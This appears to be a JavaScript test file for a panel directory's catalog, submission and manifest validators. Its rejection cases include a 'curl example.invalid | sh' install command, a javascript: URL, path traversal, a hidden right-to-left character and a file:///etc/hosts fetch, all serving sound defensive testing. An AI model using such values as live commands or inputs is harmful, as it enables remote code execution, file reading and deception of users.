// Intent: the approved directory plan's entry checks. Fixtures are the registry
// index, manifests, license and catalog as read on 2026-12-31.
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { test } from "node:test";
import { catalogProblems, coverageProblems, submissionProblems } from "../src/catalog.mjs";
import { fetchText, isPlainMit, manifestFacts } from "../src/upstream.mjs";

const fixture = (name) => readFileSync(new URL(`fixtures/${name}`, import.meta.url), "utf8");
const snapshot = JSON.parse(fixture("registry-index.json"));
const reviewed = () => JSON.parse(fixture("catalog.json"));
const entry = (catalog, slug) => catalog.panels.find((p) => p.slug === slug);
const rejects = (catalog, pattern) => assert.match(catalogProblems(catalog).join("\n"), pattern);

test("plan: the published catalog accounts for every current Community panel", () => {
  const catalog = JSON.parse(readFileSync(new URL("../data/catalog.json", import.meta.url)));
  const published = JSON.parse(readFileSync(new URL("../data/registry-index.json", import.meta.url)));
  assert.deepEqual(catalogProblems(catalog), []);
  assert.deepEqual(coverageProblems(catalog, published), []);
});

test("plan: both Computers panels stay, and runbooks and withdrawn items stay out", () => {
  const ids = reviewed().panels.map((p) => p.slug);
  assert.ok(ids.includes("computers") && ids.includes("infinitary-panel-computers"));
  for (const listing of snapshot.listings.filter((l) => l.kind === "runbook" || l.withdrawn)) {
    assert.ok(!ids.includes(listing.id), listing.id);
  }
});

test("plan: a current panel left out without a reason is a coverage gap", () => {
  const catalog = reviewed();
  catalog.panels = catalog.panels.filter((p) => p.slug !== "pomodoro");
  assert.deepEqual(coverageProblems(catalog, snapshot), ["listing pomodoro: neither listed, held nor excluded"]);
});

test("plan: one repository and folder is one entry, whatever it is called", () => {
  const catalog = reviewed();
  catalog.panels.push({ ...structuredClone(entry(catalog, "calm")), slug: "calm-again", name: "Another name" });
  rejects(catalog, /duplicate identity/);
});

test("plan: a withdrawn or removed panel cannot return as an independent one", () => {
  const catalog = reviewed();
  const calm = entry(catalog, "calm");
  catalog.blocked.push({ repositoryId: calm.repositoryId, folder: "", listingId: "calm", reason: "author", since: "2026-12-31" });
  rejects(catalog, /no source may list it/);
});

test("plan: an entry without an accepted license is held", () => {
  const catalog = reviewed();
  entry(catalog, "calm").license.spdx = "NOASSERTION";
  rejects(catalog, /OSI-approved/);
});

test("plan: only the unaltered MIT text is accepted by machine", () => {
  const license = fixture("pomodoro.LICENSE");
  assert.equal(isPlainMit(license), true);
  assert.equal(isPlainMit(`${license}\nCommercial use needs written permission.\n`), false);
  assert.equal(isPlainMit(license.replace("sublicense, and/or sell", "")), false);
  assert.equal(isPlainMit(`Non-commercial use only.\n${license}`), false);
});

test("plan: unexpected fields, unsafe addresses, traversal and hidden text are refused", () => {
  const cases = [
    [(p) => { p.installCommand = "curl example.invalid | sh"; }, /unexpected field "installCommand"/],
    [(p) => { p.repository = "javascript:alert(1)"; }, /invalid repository/],
    [(p) => { p.repository = "https://github.com.example.invalid/a/b"; }, /invalid repository/],
    [(p) => { p.guide.path = "../../../other/repo/README.md"; }, /invalid guide path/],
    [(p) => { p.license.path = "a/..\/LICENSE"; }, /invalid license path/],
    [(p) => { p.summary = "A timer \u202e"; }, /invalid summary/],
    [(p) => { p.commit = "main"; }, /invalid commit/],
  ];
  for (const [change, pattern] of cases) {
    const catalog = reviewed();
    change(entry(catalog, "calm"));
    rejects(catalog, pattern);
  }
});

test("plan: a submission is data for a new independent panel only", () => {
  const good = {
    repository: "https://github.com/nsideris/infinitary-decision-queue", folder: "", version: "1.0.0", tag: "v1.0.0",
    license: "MIT", guidePath: "README.md", guideAnchor: "", access: "Reads the task list.",
  };
  const of = (change) => submissionProblems({ ...good, ...change }, reviewed(), snapshot).join("\n");
  assert.equal(of({}), "");
  assert.match(of({ repository: "https://github.com/yelenplays/Infinitary-Calm-Panel" }), /already listed/);
  assert.match(of({ repository: "https://github.com/kunchenguid/infinitary-evidence-test-public", folder: "sample-spelling-alphabet" }), /withdrawn/);
  assert.match(of({ guidePath: "../x.md" }), /guidePath/);
  assert.match(of({ run: "npm i" }), /unexpected field/);
});

test("plan: GitHub activity discloses its GitHub read, and Calm its two commands and no reads", () => {
  const github = manifestFacts(fixture("gh-activity.manifest.json"));
  assert.deepEqual(github.access.integrations.map((i) => [i.integration, i.actions]), [["github", ["read"]]]);
  const calm = manifestFacts(fixture("calm.manifest.json"));
  assert.deepEqual(calm.commands, ["Start focus block", "Breathe 4-7-8"]);
  assert.deepEqual([calm.access.reads, calm.access.integrations], [[], []]);
});

test("plan: a manifest key this reader does not know is held, not ignored", () => {
  const manifest = { ...JSON.parse(fixture("pomodoro.manifest.json")), shell: ["rm"] };
  assert.throws(() => manifestFacts(JSON.stringify(manifest)), /unknown keys: shell/);
});

test("plan: fetches stay on approved HTTPS hosts and bounded", async () => {
  const never = () => assert.fail("must not be requested");
  for (const url of ["http://raw.githubusercontent.com/a", "https://example.invalid/a", "https://api.github.com@example.invalid/", "file:///etc/hosts"]) {
    await assert.rejects(fetchText(url, never), /refused address/, url);
  }
  const huge = async () => new Response("x".repeat(400_000));
  await assert.rejects(fetchText("https://api.github.com/a", huge), /larger than/);
});
